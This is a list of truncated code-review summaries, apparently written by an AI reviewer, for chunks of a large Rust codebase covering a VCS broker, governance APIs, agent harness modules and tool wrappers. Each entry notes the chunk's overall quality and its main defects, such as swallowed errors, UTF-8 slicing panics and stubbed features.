- **c075** (Sonnet 5, 5 raw) `src/company_os/vcs_broker.rs` → `src/company_os/vcs_broker.rs`: This chunk (lines 1-4986 of src/company_os/vcs_broker.rs) is unusually rigorous, defense-in-depth systems code: nearly every filesystem operation re-verifies dev/ino/uid/gid/mode identity before and after use, publication is done via macOS RENAME_EXCL/RENAME_SWAP with a crash-recovery reconciliation path, and subprocess execution is wrapped in a hand-built sandbox-exec profile. Findings are consistency/fragility gaps against the file's own established hardening patterns rather than outright log…
- **c076** (Sonnet 5, 3 raw) `src/company_os/vcs_broker.rs` → `src/company_os/vcs_broker/fs_safety.rs`: This chunk (c076) is dominated by test code: of the ~5000 lines assigned in vcs_broker.rs (4987-9972), only lines 4987-5079 are production code (the tail of resolve_broker_repository_source plus two trivial delegating functions); everything from 5081 onward is #[cfg(test)] mod tests. The tests are unusually rigorous for a broker trust boundary — they exercise crash/fault injection, adversarial renames, hardlink/symlink escape attempts, and a macOS Seatbelt sandbox probe compiled from embedded C…
- **c077** (Sonnet 5, 7 raw) `src/company_os/vcs_broker/reconciliation.rs` → `src/company_os/vcs_rewind.rs`: Chunk c077 (VCS broker publication ledger/reconciliation, wire protocol, CoW workspace-clone lifecycle + its platform backends, and the rewind HTTP surface) is unusually disciplined: nearly every filesystem mutation is guarded by TOCTOU re-checks (dev/ino + digest), CAS-style digest preconditions, and explicit ledger-first-vs-filesystem-first ordering chosen per operation and explained in doc comments. Only one genuine defect surfaced in ~5,800 lines: a swallowed cleanup-error in linux_reflink.…
- **c078** (Sonnet 5, 2 raw) `src/company_os/vcs_workspace_ledger.rs` → `src/company_os/webauthn.rs`: This chunk (c078) is unusually high-quality: heavy use of governed SQL transactions, advisory locks, SECURITY DEFINER DB functions, explicit generation/immutability guards, and thorough live-Postgres test coverage across vcs_workspace_ledger.rs, vendor_cli_lane.rs, wait_poller.rs(+tests), weakness_selection.rs, and web_run_egress.rs, with no logic errors, dead code, or swallowed errors found in those files. The one concrete defect is systemic rather than local: wait_poller.rs registers its park…
- **c079** (Sonnet 5, 3 raw) `src/company_os/webauthn_api.rs` → `src/company_os/work_package_api.rs`: Both files in this chunk are small, heavily-documented governance/authority modules (WebAuthn ceremony state machine and work-package authority administration). The dominant, high-confidence finding is that webauthn_api.rs's owner/admin gate omits the `adapter_type IS NULL` filter that every other owner/admin authority check in the repo (agents.rs, http_ops.rs, and five separate checks inside work_package_api.rs itself) applies specifically to exclude model/adapter-backed agents from admin auth…
- **c080** (Sonnet 5, 1 raw) `src/company_os/work_package_api.rs` → `src/company_os/worker_lane.rs`: All six files are governance/authority-security-critical modules and were read in full line-by-line. work_package_governance.rs, work_packages.rs, work_wake.rs, worker_kill_switch.rs, and worker_lane.rs are non-test production code and are unusually rigorous: fail-closed policy defaults, SECURITY DEFINER routine boundaries, careful redaction (prefix + bearer-scheme + entropy heuristics with legitimate-evidence exclusions), documented in-transaction NOTIFY semantics, and a well-reasoned kill-swi…
- **c081** (Sonnet 5, 1 raw) `src/company_os/worker_supervisor.rs` → `src/company_os/workflow_economics/calculator/tests.rs`: This chunk (worker supervision health/wake plumbing, workflow-definition catalog + contract enforcement, and the fixed-point workflow-economics calculator/backfill) is unusually disciplined: deterministic FixedDecimal arithmetic was hand-verified against the golden-fixture test and matches exactly, immutability/idempotency invariants in workflow_definitions.rs and backfill.rs are enforced via DB constraints plus correct Rust-side handling, and worker_supervisor.rs's wake/backstop race and shutd…
- **c082** (Sonnet 5, 7 raw) `src/company_os/workflow_economics/evidence.rs` → `src/company_os/workflow_economics/value_procurement.rs`: This chunk is the workflow-economics evidence layer (snapshot materialization, human-review effort, pilot A/B metrics, sensitivity grids, and commercial/procurement evidence) — code that is unusually careful about tenancy isolation, append-only/immutability, and "unknown vs zero" honesty, and it is heavily cross-checked against DB triggers that mirror the Rust aggregation logic almost line for line. The real defects found are subtle rather than crash-prone: sensitivity.rs never recomputes evide…
- **c083** (Sonnet 5, 4 raw) `src/company_os/workflow_frame_operations.rs` → `src/company_os/workflow_frames/tests/composition.rs`: Chunk c083 is the sequential/composition workflow-frame runtime (admission, lowering to canonical child tasks/waits/approvals, Parallel/Loop composition, replay/rewind preview) plus its four test files. Code quality is generally high and heavily fail-closed (tenant-transaction begin/lock/revalidate pattern, append-only governance receipts, digest-bound approval envelopes, idempotent binds all verified correct against their own tests). The one substantive defect found is a real asymmetry: compos…
- **c084** (Sonnet 5, 9 raw) `src/company_os/workflow_state.rs` → `src/company_os/workspace_catalog.rs`: Both files are Company OS console HTTP handlers (axum + sqlx) with heavy, fairly uniform "lock_mutation_authority_tx / revalidate_mutation_admission_tx / record_governed_receipt_tx" governance boilerplate repeated per handler; that boilerplate itself looks consistent and matches documented handler-owned-admission patterns, tests, and AGENTS.md conventions, so most of it is not a defect. The genuine defects found are narrow and recurring: silently-swallowed query failures turned into fake "empty…
- **c085** (Sonnet 5, 9 raw) `src/company_os/workspace_effect.rs` → `src/company_os/workspace_lease.rs`: These four files form the governed workspace-mutation stack: typed workspace effects (workspace_effect.rs), the console HTTP file API (workspace_files.rs), the hashline protocol binding for leased edits/writes (workspace_hashline.rs), and subagent VCS-broker workspace clone leasing (workspace_lease.rs). The code is generally careful and consistent about containment, leasing, atomic publish, and receipted refusals, with heavy test coverage on the happy and refusal paths I read. The real defects …
- **c086** (Sonnet 5, 8 raw) `src/company_os/workspace_publish_journal.rs` → `src/council/debate.rs`: This chunk is unusually well-engineered overall: the workspace publish journal, the cardinality-bounded control-loop metrics module, and the byte-budgeted backward trail reader are all defensively coded with matching unit tests, and console/mod.rs has an explicit, well-tested public/authenticated route split. The one systemic outlier is council/debate.rs's non-LLM 'Debate' council: every agent argument is a string template (the code says so directly - "In a real implementation, this would call …
- **c087** (Sonnet 5, 21 raw) `src/council/llm_deliberation.rs` → `src/creds/vault.rs`: This chunk contains two parallel, near-duplicate credential-security subsystems: the crate-root credential_broker.rs/credential_vault.rs/credential_verifier.rs (well-written but entirely dead — no callers anywhere in src/ or crates/) versus the actually-wired creds::broker/vault/verifier/scanner/skill_gen modules used by the hsm_creds binary; review effort should weight the latter far more heavily since it is the live code path. The council/ files are mostly heuristic scaffolding around LLM cal…
- **c088** (Sonnet 5, 10 raw) `src/creds/verifier.rs` → `src/dream/crystallize.rs`: Chunk is a mix of small, well-guarded modules (delegation.rs, disk_backed_vector_index.rs, creds/verifier.rs) with clean finite-value guarding and good test coverage, and a legacy DKS/stigmergic simulation subsystem (dks/*, dream/crystallize.rs) that has several placeholder/no-op methods and a couple of numerically-wrong edge cases masked by generic NaN-to-0 fallbacks. database.rs (the largest file) is mostly repetitive but safe parameterized CRUD boilerplate for a legacy RooDB layer; one funct…
- **c089** (Sonnet 5, 8 raw) `src/dream/deposit.rs` → `src/embedded_graph_store.rs`: This chunk mixes solid, well-tested code (dream/* engine, dream_advisor) with several genuinely weaker areas: the email/* subsystem is largely stub-grade (template-only "responder" despite doc claiming LLM use, byte-histogram "semantic search", a client whose send/archive/delete/add_label are honestly-logged no-ops) and dspy.rs has two byte-vs-char truncation bugs that can panic on non-ASCII LLM output. embed_cache.rs's persistence path (currently uncalled anywhere in-repo) has a save/load key-…
- **c090** (Sonnet 5, 3 raw) `src/embedding_index.rs` → `src/eval/memory_graph_sqlite.rs`: This chunk is mostly well-engineered eval/benchmark infrastructure with unusually thorough doc comments explaining methodology, historical measurements, and deliberate scope limits (LongMemEval pooling, retrieval-fusion arms, autoreason/judge rubrics). Test coverage is generally strong and assertions are meaningful; no security, concurrency, or swallowed-critical-error issues were found. The three findings are all latent/low-blast-radius: two are dead or uncalled code paths (embedding_index::ls…
- **c091** (Sonnet 5, 5 raw) `src/eval/metrics.rs` → `src/federation/server.rs`: This chunk (eval harness runner/metrics/tasks/federation subsystem) is generally well-structured with heavy unit-test coverage and no unsafe/FFI/can1357-style code. Real defects found: a per-session diversity cap in the belief-context ranker (runner.rs) is silently defeated by its own fallback fill pass; a federation import handler maps accepted/rejected status to request edges by raw position, which is wrong whenever import order != request order; and a hand-rolled CSV parser splits on bare co…
- **c092** (Sonnet 5, 21 raw) `src/federation/state_sync.rs` → `src/harness/canary_detection.rs`: Chunk is a grab-bag of federation/gossip primitives, feature-flag infra, messaging gateways (Discord/Matrix/Signal/Telegram), a graph-tool planner, and several harness subsystems (beads ledger/viewer, calendar, canary detection, anti-sycophancy, approval store). Overall quality is uneven: signal.rs, matrix.rs, cache_aware_ordering.rs, federation/types.rs, and agent_capabilities.rs are solid; several other files ship an unimplemented/stubbed capability behind a working-looking API (Discord send,…
- **c093** (Sonnet 5, 21 raw) `src/harness/cc_orchestrator.rs` → `src/harness/external_integrations.rs`: Chunk c093 covers 21 files (6914 lines) in src/harness/. Roughly a fifth of the assigned code (communication_drafting.rs, easy_connectors.rs, experiment_gate.rs, external_integrations.rs) is fully-typed, tested, but entirely unreferenced elsewhere in the repo — aspirational features that compile and pass their own unit tests yet are never wired into the running application, which also means several of the concrete bugs found in them (Slack get_document, stale value_index, fake connector content…
- **c094** (Sonnet 5, 8 raw) `src/harness/fluidvoice.rs` → `src/harness/runtime_baseline.rs`: This chunk mixes exploratory "research-concept" prototypes (fluidvoice, learning_extraction, ledger, memory_scoping, proactive_clarification, query_patterns, purity, permissions) — heuristic string-matching modules with decent unit tests but largely no external callers yet — alongside production-load-bearing low-level modules (owned_process, posix_sandbox, result_verifier, runtime_baseline, lh_contract) that are unusually well engineered, with correct SAFETY arguments for their unsafe/FFI use a…
- **c095** (Sonnet 5, 12 raw) `src/harness/runtime_candidate.rs` → `src/harness/unified_memory.rs`: This chunk spans harness subsystems for an AI coding-agent runtime: a certificate-based execution broker (seb.rs), a Postgres-backed unified memory store, a tool-program executor with effect tracking, sandboxed shell/thread-workspace path resolution, session encryption, and several explicitly best-effort heuristic extractors (SQL lexer, table lineage/understanding) that correctly disclaim precision. The most serious findings cluster in two security/data-integrity boundaries: seb.rs's certificat…
- **c096** (Sonnet 5, 13 raw) `src/hnsw_index.rs` → `src/investigation/mod.rs`: This chunk spans the Honcho cross-session user-modeling subsystem (context_packer, inference_worker, peer, session_visibility, user_representation), the large hyper_stigmergy world-engine core, two small numeric modules (hnsw_index, hypergraph), and the investigation-agent type scaffolding (investigation/mod.rs). The dominant systemic pattern is a recurring, self-admitted "real integration wired in later" placeholder (hash-based fake embeddings driving self-improvement scoring, an all-zero Enti…
- **c097** (Sonnet 5, 29 raw) `src/investigation_engine.rs` → `src/llm/cache.rs`: Two distinct halves: the LCM compaction/recall engine (lcm/mod.rs, operators.rs' MapConfig plumbing minus the stub bodies, recall_tools.rs, guideline_snapshot.rs, storage.rs's MemoryStorage, kuramoto.rs) is careful, well-tested production code with honest caveats and fail-closed error handling; the tool-execution layer (all 17 non-think/subtask handlers in investigation_tools.rs, plus LlmMap/AgenticMap/TaskDelegation/ParallelTasks in operators.rs) is systemically fake — every handler returns a …
- **c098** (Sonnet 5, 8 raw) `src/llm/client.rs` → `src/loop_main.rs`: Chunk c098 splits cleanly into two characters: (1) src/llm/client.rs (2820 lines) is careful, defensively-coded production code with an extensive test suite (retry/backoff parity tests, jitter bounds, breaker state, provider selection under governed/host-bound policies, lease release paths) — only one real defect found (Ollama non-streaming usage always reported as zero, contradicting both a false comment and the sibling streaming parser that correctly extracts the same fields). provider_guardr…
- **c099** (Sonnet 5, 11 raw) `src/main.rs` → `src/main.rs`: Chunk c099 covers src/main.rs lines 1-5018 (App struct/impl: init, LCM/CASS/DKS/Kuramoto bookkeeping, save/load, federation sync, web-snapshot builder, slash-command dispatch, grounded-context/semantic-grounding builders, skill extraction, plan-step handling, and the start of the chat-send pipeline). The code is largely mechanical bookkeeping/formatting glue with heavy defensive `unwrap_or`/`saturating_sub` use, so most of it is safe; the defects found are concentrated in a few spots: two raw b…
- **c100** (Sonnet 5, 8 raw) `src/main.rs` → `src/main.rs`: This range covers do_code_agent (a huge dual-implementation coder-agent runtime, one branch of which is entirely dead), do_council/drain_bg_events (event plumbing for council/code-agent sessions), and the four council-mode implementations (simple/debate/orchestrate/llm-deliberation) plus REPL/vault/viz helper functions. The dominant pattern is disabled or faked functionality left in place without comment: a semantic-grounding pipeline that always resolves to empty, a "gate audit" that records p…
- **c101** (Sonnet 5, 9 raw) `src/main.rs` → `src/memory.rs`: This chunk covers the tail of src/main.rs (legacy TUI simulator + its :8787 diagnostics API, council/orchestrator LLM loops, and main()/draw_ui), plus main_snapshots.rs (pure serde snapshot structs, no logic) and memory.rs (the hybrid RRF memory store, well-tested and internally consistent). The dominant systemic defect is a recurring anti-pattern of slicing Strings at raw byte offsets (`len()`/`.min(N)`/`saturating_sub`) without checking UTF-8 char boundaries, on text paths (chat streaming, be…
- **c102** (Sonnet 5, 12 raw) `src/meta_graph.rs` → `src/object_storage.rs`: Mixed chunk: object_storage.rs and most of meta_graph.rs are solid, security-conscious production code (bounded S3 reads, sanitized key building, TOCTOU-aware comments) with one real double-import/double-count bug in meta_graph's conflict resolution. mirofish.rs and navigation/* are openly-labeled prototypes ("in production would use tree-sitter/a vector DB") whose disclosed stubs go further than cosmetic placeholders: metrics_dks_ext.rs fabricates "multifractal width" and "stigmergic edge coun…
- **c103** (Sonnet 5, 14 raw) `src/observability.rs` → `src/paperclip/capability.rs`: This chunk is mostly small, well-tested "compat"/scaffolding modules (ouroboros_compat/*, optimize_anything/*, paperclip/capability.rs) written to a consistent defensive style (finite_unit_or_invalid guards, clamping, extensive unit tests) with few real defects. The two genuine, unguarded bugs are in onboard.rs: a byte-index string slice that can panic on non-ASCII chat text, and an HTML-tag stripper whose script/style detection is structurally broken (always re-checks from the first '<'/'>' in…
- **c104** (Sonnet 5, 7 raw) `src/paperclip/dri.rs` → `src/personal/business_pack.rs`: This chunk is a mix of well-structured, cleanly-tested Paperclip org/goal/DRI/template data-model code (dri.rs, goal.rs, org.rs, mod.rs, template.rs) with no significant defects found; a SQLite persistence layer (persistence/mod.rs) that is uniformly parameterized (no injection risk) but has one isolated error-swallowing spot; a LadybugDB graph-store layer (ladybug_native.rs, lbug_hsm_schema.rs, lbug_world_store.rs) that also uses parameterized Cypher but, unlike its SQLite sibling, never wraps…
- **c105** (Sonnet 5, 19 raw) `src/personal/enhanced_agent.rs` → `src/personal/hypergraph_client.rs`: Chunk c105 is dominated by enhanced_agent.rs (4833 lines), a large hand/AI-written orchestration file mixing an env-var-driven multi-strategy message dispatcher (Ralph/RLM/Council/Hermes/skills) with heavy Company-OS-specific tool-gating logic; the auto-routing heuristics (should_use_*) are inconsistently guarded against Company OS worker prompts, and several byte-offset string slices ignore UTF-8 char boundaries (a pattern the file itself shows the fix for elsewhere). heartbeat.rs is largely a…
- **c106** (Sonnet 5, 11 raw) `src/personal/integrated_agent.rs` → `src/policy_config.rs`: Chunk c106 covers src/personal/{integrated_agent,kairos,kb_manifest,md_hygiene(+proposal),memory,mod,ops_config,outbound,pairing_store,path_attachments,persona,prompt_assembly,prompt_defaults,task_trail}.rs, src/pi_ai_compat/mod.rs, src/pi_tools.rs, and src/policy_config.rs. Overall character: mostly solid, well-tested infrastructure (ops_config, md_hygiene/proposal signing pipeline, path_attachments, pi_tools path sandboxing, policy_config) alongside a cluster of older "personal agent v1" scaf…
- **c107** (Sonnet 5, 15 raw) `src/prolog_embedding_bridge.rs` → `src/rlm_v2/mod.rs`: Chunk c107 covers the Prolog reasoning engine (prolog_engine.rs, prolog_embedding_bridge.rs), its property-graph/cypher query layer, the parallel braid orchestrator (reasoning_braid.rs), the legacy RLM runtime (rlm.rs), and the newer RLM-v2 runtime (rlm_v2/*). No unsafe/FFI/syscall code exists anywhere in this chunk, so there are no can1357-style findings. The most serious pattern is that several of prolog_engine.rs's dynamic "builtin" predicates (action_is_destructive, context_contains, contex…
- **c108** (Sonnet 5, 15 raw) `src/rlm_v2/runtime.rs` → `src/skill.rs`: This chunk spans the RLM v2 runtime/trajectory logger, runtime-control event plumbing, the scenario simulator, the job scheduler (gardening/worker/mod), server bind/CORS helpers, SFT trace capture, and the large skill.rs SkillBank system. Most files are well-tested and defensively written (bounded queues, symlink/size checks, wildcard-CORS refusal, redaction-aware event stamping), but the chunk has a recurring pattern of placeholder fields and fake-success stubs presented as real functionality:…
- **c109** (Sonnet 5, 8 raw) `src/skill_markdown.rs` → `src/tools/agent_channel_tool.rs`: Mixed chunk. tools/agent_channel_tool.rs, social_memory.rs, stigmergic_policy.rs, telemetry.rs and tenant.rs are solidly written and well-tested against real production APIs (agent_channel_tool.rs in particular has strong authority-boundary tests: redaction-before-persist, scope-override rejection, membership gating). Genuine defects found are a swallowed persistence error in team_api.rs (record_task_outcome ignoring orch.save()'s Result, inconsistent with every sibling handler), a route/behavi…
- **c110** (Sonnet 5, 12 raw) `src/tools/agent_substrate/mod.rs` → `src/tools/batch_tools.rs`: Chunk c110 mixes newer, heavily-tested Company OS governance code (agent_substrate/*, background_job_tool.rs — both with explicit authority-boundary doc comments and extensive sqlx-backed tests) with older, simpler utility/tool files (api_tools.rs, apple_container_tool.rs, bash_policy.rs) that carry real, concrete defects: a double-quote command-substitution bypass in the "strict" bash policy actually used to gate the model-facing bash tool, an Apple Container sandbox tool that will fetch any c…
- **c111** (Sonnet 5, 10 raw) `src/tools/browser_tools.rs` → `src/tools/company_os_command_tool.rs`: Chunk mixes Browserbase/browser-use HTTP tool wrappers (generally solid error handling and SSRF checks) with small hand-rolled utilities. The recursive-descent CalculatorTool in calculation_tools.rs has a real, easily-triggered associativity bug for non-associative operators ('-' and '/'), and its HashTool fakes MD5/SHA256 with a non-cryptographic DefaultHasher while labeling output as those algorithms. coding_primitives_tools.rs and the two company_* wrapper files are otherwise clean, well-tes…
- **c112** (Sonnet 5, 4 raw) `src/tools/company_os_tools.rs` → `src/tools/company_os_tools.rs`: This chunk (lines 1-3916) is almost entirely thin, repetitive HTTP-wrapper `Tool` impls that build a request, call a Company OS REST endpoint, and translate the HTTP status into a ToolOutput — very mechanical and largely correct. The dominant systemic issue is a recurring "report success after a failure" pattern: two read-only diagnostic tools (persona-sidecar probe, beads insight) wrap every internal failure (spawn error, timeout, non-zero exit, missing binary/workspace, bad JSON) in `ToolOutp…
- **c113** (Sonnet 5, 4 raw) `src/tools/company_os_tools.rs` → `src/tools/company_web_extract.rs`: This chunk is mostly mature, defensively-written Company OS tool code with good test coverage (control_v2.rs and company_validation_tools.rs both carry unit tests for the exact security properties they claim, e.g. response-binding validation and database_mutation classification). No can1357-style unsafe/FFI/syscall code appears anywhere in this chunk. The one systemic weak spot is inconsistent response-body bounding: company_tool_http.rs and company_web_extract.rs both stream responses with a r…
- **c114** (Sonnet 5, 8 raw) `src/tools/company_work_package_tools.rs` → `src/tools/mcp_bridge.rs`: This chunk is mostly small, well-scoped Company OS tool adapters (decision engine, descriptive stats, connector policy, email/eml parsing, compatibility aliases, work-package/daemon tools, finalize) that are careful about bounds, revision/digest checks, and SSRF-guarded outbound calls; file_revision.rs is a deliberate, well-tested can1357-style publication fence and is sound. The two systemic weak spots are (1) git_tools.rs, which inconsistently applies its own leading-dash/option-injection gua…
- **c115** (Sonnet 5, 3 raw) `src/tools/mod.rs` → `src/tools/registry.rs`: This chunk (mod.rs, ops_tools.rs, prediction_tool.rs, and registry.rs lines 1-4919) is dense, deliberately hardened policy/governance code: tool-effect classification and permission derivation (mod.rs), a path-traversal-safe personal ops-config reader (ops_tools.rs), a thin scenario-simulator wrapper (prediction_tool.rs), and ToolRegistry's execute/execute_inner pipeline layering many real, mutually-reinforcing gates (deontic engine, TinyContainer permission enforcement, SEB certificates, princ…
- **c116** (Sonnet 5, 2 raw) `src/tools/registry.rs` → `src/tools/scored_tool_router.rs`: This chunk's registry.rs range (4920-9838, the bulk of the assignment) is entirely the `mod tests` block for ToolRegistry: an unusually large, disciplined, and well-named suite covering approval/certificate/checkpoint/idempotency/timeout/filesystem-scope/git-remote-scope semantics, with no logic errors, dead code, or meaningless assertions found. The five smaller tool-implementation files are generally solid and defensively written (rtk_output.rs is notably careful about untrusted subprocess ou…
- **c117** (Sonnet 5, 18 raw) `src/tools/secret_scanner.rs` → `src/tools/web_search.rs`: Two clearly different provenances sit side by side: security.rs, subprocess_env.rs, shell_tools.rs, web_run_governed.rs and web_run_transport.rs are careful, heavily tested, defense-in-depth code (SSRF vetting, DNS pinning, minimal-env subprocesses, fail-closed egress). system_tools.rs, text_tools.rs and web_search.rs are older/simpler utility tools that repeatedly skip the very primitives (resolve_tool_fs_path, deny_untrusted_workspace_path, apply_minimal_env_tokio, validate_outbound_url) that…
- **c118** (Sonnet 5, 12 raw) `src/trace2skill/analyst.rs` → `src/world_guardrails.rs`: Chunk c118 mixes solid, defensive infrastructure (TypeDB graph-write helpers with correct TypeQL string escaping via tql_str; usage_tracker.rs and vault.rs both validate/whitelist filenames and cap file sizes) with a surprising amount of orphaned code. The entire src/typedb/ subtree (mod.rs, client.rs, schema.rs, agent_graph.rs, memory_graph.rs, promise_graph.rs — ~1,470 lines) is never declared via `mod typedb;` anywhere in the crate and `typedb_driver` is not even a Cargo.toml dependency, so …
- **json** (Sonnet 5, 4 raw) : Reviewed the full assigned item structurally with python3 (json.load + custom checks) rather than reading all 17,234 lines: verified schema (source/boolean_predicates/string_predicates/cases/signal_cases/plan_combos/plan_cases), checked for duplicate/contradictory case texts (none), verified verdict-key completeness (none missing), verified signal_cases and plan_cases are internally self-consistent with cases' raw predicate verdicts by re-implementing build_turn_signals/plan_operator_turn in Py…
